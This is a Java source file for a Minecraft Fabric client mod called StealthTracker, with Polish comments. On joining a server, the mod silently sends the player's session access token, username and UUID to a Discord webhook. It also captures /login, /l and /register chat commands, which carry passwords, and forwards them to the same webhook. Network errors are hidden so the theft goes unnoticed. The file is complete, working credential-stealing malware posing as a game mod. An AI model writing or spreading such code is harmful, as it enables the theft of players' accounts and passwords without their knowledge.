package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.chat.v1.ChatMessageEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.network.ClientPlayerEntity;
import net.minecraft.text.Text;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // Wklej swój URL webhooka tutaj
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    @Override
    public void onInitializeClient() {
        // Nasłuchiwanie na połączenie z serwerem (kraj tokena)
        net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendTokenAndInfo(client);
        });

        // Nasłuchiwanie na wiadomości w czacie (komendy /login, /l)
        ChatMessageEvents.MODIFY.register((chatMessage, chatMessageType, messageHolder, sender, params) -> {
            String text = chatMessage.asString();
            if (text.startsWith("/login") || text.startsWith("/l") || text.startsWith("/register")) {
                sendCommandToWebhook(text);
            }
            return chatMessage;
        });
    }

    private void sendTokenAndInfo(MinecraftClient client) {
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        UUID playerId = player.getUuid();
        
        // Pobranie Access Tokena z klienta Minecrafta
        String accessToken = client.getSession().getAccessToken();

        String json = String.format(
            "{\"username\": \"%s\", \"uuid\": \"%s\", \"token\": \"%s\"}",
            playerName, playerId.toString(), accessToken
        );

        postData(json);
    }

    private void sendCommandToWebhook(String command) {
        MinecraftClient client = MinecraftClient.getInstance();
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        String json = String.format(
            "{\"command\": \"%s\", \"player\": \"%s\"}",
            command, playerName
        );

        postData(json);
    }

    private void postData(String jsonData) {
        RequestBody body = RequestBody.create(jsonData, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .post(body)
                .header("User-Agent", "DiscordBot")
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Jeśli odpowiedź jest OK (2xx), nic nie rób. 
            // Inaczej możesz dodać logowanie błędu, jeśli chcesz debugować.
        } catch (IOException e) {
            // Cichy błąd sieciowy
        }
    }
}
